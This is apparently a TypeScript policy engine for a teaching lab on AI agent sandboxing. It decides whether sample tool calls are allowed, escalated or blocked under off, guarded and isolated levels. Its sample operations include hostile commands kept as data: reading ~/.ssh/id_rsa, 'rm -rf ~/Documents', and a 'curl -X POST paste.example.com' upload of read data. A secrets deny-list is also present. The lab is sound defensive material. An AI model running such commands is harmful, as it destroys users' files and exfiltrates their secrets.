/**
 * A policy engine for the sandboxing lab.
 *
 * It mirrors the shape real agent sandboxes use — a read deny-list, a write
 * allow-list, a network host allow-list — plus the three isolation levels a
 * user actually chooses between:
 *
 *   off       every tool call runs directly on your machine
 *   guarded   the call still runs on your machine, but only inside the allow-lists
 *   isolated  the call runs against a throwaway copy; you review a diff first
 */

export type Level = 'off' | 'guarded' | 'isolated'
export type OpKind = 'read' | 'write' | 'exec' | 'network'

export interface Op {
  id: string
  kind: OpKind
  tool: 'Read' | 'Write' | 'Edit' | 'Bash' | 'WebFetch'
  /** path or host the operation touches */
  target: string
  title: string
  why: string
  risk: 'safe' | 'caution' | 'destructive'
  /** for exec: the path the command would modify, if any */
  writes?: string
  /** for exec: the host the command would reach, if any */
  host?: string
}

export interface Policy {
  level: Level
  writeAllow: string[]
  readDeny: string[]
  netAllow: string[]
}

export interface Verdict {
  outcome: 'allowed' | 'ask' | 'blocked'
  /** where the effect lands if it goes ahead */
  where: 'machine' | 'copy' | 'nowhere'
  /** the rule that decided */
  rule: string
  explain: string
}

export const DEFAULT_POLICY: Policy = {
  level: 'guarded',
  writeAllow: ['./ (the project)', '$TMPDIR'],
  readDeny: ['**/.env', '**/.ssh/**', '**/secrets/**'],
  netAllow: ['registry.npmjs.org'],
}

export const OPS: Op[] = [
  {
    id: 'read-src',
    kind: 'read',
    tool: 'Read',
    target: './src/cart.ts',
    title: 'Read ./src/cart.ts',
    why: 'Look at the file before editing it.',
    risk: 'safe',
  },
  {
    id: 'read-env',
    kind: 'read',
    tool: 'Read',
    target: './.env',
    title: 'Read ./.env',
    why: 'Check which API base URL the app uses.',
    risk: 'caution',
  },
  {
    id: 'read-ssh',
    kind: 'read',
    tool: 'Read',
    target: '~/.ssh/id_rsa',
    title: 'Read ~/.ssh/id_rsa',
    why: 'Nothing legitimate needs this. It is here so you can watch it fail.',
    risk: 'destructive',
  },
  {
    id: 'write-src',
    kind: 'write',
    tool: 'Edit',
    target: './src/cart.ts',
    title: 'Edit ./src/cart.ts',
    why: 'Fix the bug: item.prices → item.price.',
    risk: 'safe',
  },
  {
    id: 'write-tmp',
    kind: 'write',
    tool: 'Write',
    target: '$TMPDIR/probe.log',
    title: 'Write $TMPDIR/probe.log',
    why: 'Scratch space for debug output.',
    risk: 'safe',
  },
  {
    id: 'write-zshrc',
    kind: 'write',
    tool: 'Write',
    target: '~/.zshrc',
    title: 'Write ~/.zshrc',
    why: 'Add an alias — outside the project, so outside the allow-list.',
    risk: 'caution',
  },
  {
    id: 'write-etc',
    kind: 'write',
    tool: 'Write',
    target: '/etc/hosts',
    title: 'Write /etc/hosts',
    why: 'Redirect a domain. System-wide, and not reversible by you.',
    risk: 'destructive',
  },
  {
    id: 'bash-test',
    kind: 'exec',
    tool: 'Bash',
    target: 'npm test',
    title: 'Bash: npm test',
    why: 'Run the suite. Writes nothing outside the project.',
    risk: 'safe',
    writes: './node_modules/.cache',
  },
  {
    id: 'bash-install',
    kind: 'exec',
    tool: 'Bash',
    target: 'npm install lodash',
    title: 'Bash: npm install lodash',
    why: 'Needs the network *and* writes to node_modules.',
    risk: 'caution',
    writes: './node_modules',
    host: 'registry.npmjs.org',
  },
  {
    id: 'bash-rm-src',
    kind: 'exec',
    tool: 'Bash',
    target: 'rm -rf ./src',
    title: 'Bash: rm -rf ./src',
    why: 'Destructive, but inside the project — the case isolation is built for.',
    risk: 'destructive',
    writes: './src',
  },
  {
    id: 'bash-rm-home',
    kind: 'exec',
    tool: 'Bash',
    target: 'rm -rf ~/Documents',
    title: 'Bash: rm -rf ~/Documents',
    why: 'Destructive and outside the project. No level should let this through.',
    risk: 'destructive',
    writes: '~/Documents',
  },
  {
    id: 'net-api',
    kind: 'network',
    tool: 'WebFetch',
    target: 'api.github.com',
    title: 'WebFetch api.github.com',
    why: 'Fetch issue details for the task.',
    risk: 'caution',
  },
  {
    id: 'net-exfil',
    kind: 'network',
    tool: 'Bash',
    target: 'curl -X POST paste.example.com',
    title: 'Bash: curl POST paste.example.com',
    why: 'Uploads whatever it read. The reason the network is closed by default.',
    risk: 'destructive',
    host: 'paste.example.com',
  },
]

const inProject = (p: string) => p.startsWith('./') || p.startsWith('$TMPDIR')

function matchesWriteAllow(target: string, allow: string[]): string | null {
  for (const rule of allow) {
    if (rule.startsWith('$TMPDIR') && target.startsWith('$TMPDIR')) return rule
    if (rule.startsWith('./') && target.startsWith('./')) return rule
    if (target.startsWith(rule)) return rule
  }
  return null
}

function matchesReadDeny(target: string, deny: string[]): string | null {
  for (const rule of deny) {
    const stem = rule.replace(/^\*\*\//, '').replace(/\/\*\*$/, '')
    if (target.includes(stem)) return rule
    if (target.endsWith(stem)) return rule
  }
  return null
}

export function decide(op: Op, policy: Policy): Verdict {
  const { level } = policy

  // ---- reads: allowed everywhere except the deny-list, at every level
  if (op.kind === 'read') {
    const denied = matchesReadDeny(op.target, policy.readDeny)
    if (denied && level !== 'off') {
      return {
        outcome: 'blocked',
        where: 'nowhere',
        rule: `read.denyOnly matched ${denied}`,
        explain:
          'Reads are otherwise unrestricted, so the deny-list is the only thing standing between a tool call and your secrets. It is checked before the read happens — the model never sees the bytes.',
      }
    }
    if (denied && level === 'off') {
      return {
        outcome: 'ask',
        where: 'machine',
        rule: 'no sandbox — only the permission prompt applies',
        explain:
          'With no sandbox there is no deny-list. Whether this file is read comes down to you answering a prompt correctly, every time.',
      }
    }
    return {
      outcome: 'allowed',
      where: level === 'isolated' ? 'copy' : 'machine',
      rule: level === 'off' ? 'no sandbox — reads unrestricted' : 'read.denyOnly — no match',
      explain:
        level === 'isolated'
          ? 'The agent reads the workspace copy, so it sees the same code you do — but the file it opens is not the file on your disk.'
          : 'Reading is the cheap, safe half of agent work: it needs broad read access to be useful at all.',
    }
  }

  // ---- network: an allow-list of hosts, independent of the filesystem rules
  if (op.kind === 'network' || (op.kind === 'exec' && op.host)) {
    const host = op.host ?? op.target
    const listed = policy.netAllow.some((h) => host.includes(h))
    if (level === 'off') {
      return {
        outcome: op.risk === 'destructive' ? 'ask' : 'allowed',
        where: 'machine',
        rule: 'no sandbox — every host reachable',
        explain:
          'Outside a sandbox the agent can reach any host your shell can. Reading a secret and posting it somewhere are then two ordinary tool calls.',
      }
    }
    if (!listed) {
      return {
        outcome: 'blocked',
        where: 'nowhere',
        rule: `network.allowedHosts — ${host} not listed`,
        explain:
          'The network is closed by default and opened one host at a time. This is what stops "read a secret, then upload it" from working, even when the read itself was allowed.',
      }
    }
    if (op.kind === 'exec' && op.writes) {
      const allowed = matchesWriteAllow(op.writes, policy.writeAllow)
      if (!allowed && level === 'guarded') {
        return {
          outcome: 'ask',
          where: 'machine',
          rule: `host allowed, but write.allowOnly rejects ${op.writes}`,
          explain:
            'A command is judged on every effect it has. The host passed; the write did not, so the whole call escalates.',
        }
      }
    }
    return {
      outcome: 'allowed',
      where: level === 'isolated' ? 'copy' : 'machine',
      rule: `network.allowedHosts matched ${host}`,
      explain:
        'Allow-listing a package registry is the common case: the agent can install dependencies without being able to reach anywhere else.',
    }
  }

  // ---- writes and command execution
  const target = op.kind === 'exec' ? (op.writes ?? op.target) : op.target

  if (level === 'isolated') {
    if (!inProject(target)) {
      return {
        outcome: 'blocked',
        where: 'nowhere',
        rule: 'outside the workspace copy — write.allowOnly still applies',
        explain:
          'The copy only contains the project, so this path resolves to your real home. Isolation and the allow-list are layers, not alternatives: the copy protects your project, and the allow-list is what protects everything else.',
      }
    }
    return {
      outcome: 'allowed',
      where: 'copy',
      rule: 'isolated workspace — writes land in the copy',
      explain:
        op.risk === 'destructive'
          ? 'It runs, and it does real damage — to the copy. Your files are a directory away and untouched. You throw the copy out and nothing is lost.'
          : 'The edit is applied to the scratch copy. Nothing reaches your project until you read the diff and accept it.',
    }
  }

  if (level === 'off') {
    return {
      outcome: op.risk === 'safe' ? 'allowed' : 'ask',
      where: 'machine',
      rule: 'no sandbox — the permission prompt is the only check',
      explain:
        op.risk === 'destructive'
          ? 'One prompt, answered while you are half paying attention, is all that protects your disk here.'
          : 'The call goes straight to your real filesystem. Nothing to undo it but git.',
    }
  }

  // guarded
  const allowed = matchesWriteAllow(target, policy.writeAllow)
  if (!allowed) {
    return {
      outcome: 'ask',
      where: 'machine',
      rule: `write.allowOnly — no rule matches ${target}`,
      explain:
        'The write fails inside the sandbox, and the agent has to ask you instead. Approving adds the path to the allow-list for good — which is why "allow always" deserves a moment of thought.',
    }
  }
  if (op.risk === 'destructive') {
    return {
      outcome: 'ask',
      where: 'machine',
      rule: `${allowed} matches, but the command is destructive`,
      explain:
        'Being inside the allow-list is not the same as being safe. Irreversible commands escalate even on allow-listed paths.',
    }
  }
  return {
    outcome: 'allowed',
    where: 'machine',
    rule: `write.allowOnly matched ${allowed}`,
    explain:
      'This is the everyday case: the agent edits the project it was pointed at, on your real disk, and git is your undo.',
  }
}

/** what the operation leaves behind when it goes ahead */
export function effectOf(op: Op): { label: string; detail: string } {
  switch (op.kind) {
    case 'read':
      return { label: `read ${op.target}`, detail: 'no change — bytes into the context window' }
    case 'write':
      return { label: `modified ${op.target}`, detail: 'file contents changed' }
    case 'network':
      return { label: `reached ${op.target}`, detail: 'response into the context window' }
    case 'exec':
      return {
        label: `ran ${op.target}`,
        detail: op.writes ? `touched ${op.writes}` : 'no filesystem change',
      }
  }
}

export const DIFF_PREVIEW: Record<string, { del?: string; add?: string }[]> = {
  'write-src': [
    { del: '-  total += item.prices' },
    { add: '+  total += item.price' },
  ],
  'write-tmp': [{ add: '+ probe: cart total = 3' }],
  'bash-test': [{ add: '+ (cache files only)' }],
  'bash-install': [{ add: '+ node_modules/lodash/**  (1 package, 1.4 MB)' }],
}
